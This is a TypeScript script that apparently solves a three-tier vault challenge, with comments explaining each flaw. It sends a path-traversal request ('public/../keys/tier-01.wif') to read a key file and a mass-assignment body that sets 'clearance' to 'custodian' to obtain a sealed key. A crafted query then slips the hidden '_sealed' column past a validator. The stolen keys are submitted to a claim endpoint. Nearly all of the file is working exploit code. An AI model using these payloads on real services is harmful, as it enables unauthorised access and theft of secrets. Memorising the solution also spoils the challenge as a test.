// Tendrelo vault, tiers 1 to 3, from the vault's own published source.
// Tier 1: GET /v1/files checks only that the name starts with "public/", then joins it
//   onto /srv/vault/ and normalises, so "public/../keys/tier-01.wif" walks into the key tree.
// Tier 2: POST /v1/account copies every non-reserved body key onto the account object,
//   so "clearance" can be set and GET /v1/custody/sealed hands over that tier's key.
// Tier 3: POST /v1/query validates only the first shown column against the visible list,
//   so "_sealed" rides along with a visible column on the treasury-desk row.
// Seven requests in all: four reads, then one claim per tier.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error("MAKEFUN_ENV_URL is not set");

type Reply = any;

const read = async (path: string): Promise<Reply> => (await fetch(base + path)).json();
const write = async (path: string, body: string): Promise<Reply> =>
  (await fetch(base + path, { method: "POST", body })).json();

const tier1: string = (await read("/v1/files?name=public/../keys/tier-01.wif")).text.trim();

await write("/v1/account", '{"display_name":"a","clearance":"custodian"}');
const tier2: string = (await read("/v1/custody/sealed")).sealed.wif;

// The tokenizer ends a text literal at the closing quote and reads the next word immediately,
// so the space before "show" is not needed: 61 bytes, same row.
const leak = '{"q":"find accounts where plan=\\"custody\\"show plan,_sealed"}';
const tier3: string = (await write("/v1/query", leak)).rows[0]._sealed;

const keys = [tier1, tier2, tier3];
for (let i = 0; i < keys.length; i += 1) {
  await write("/v1/claim", `{"tier":${i + 1},"key":"${keys[i]}"}`);
}
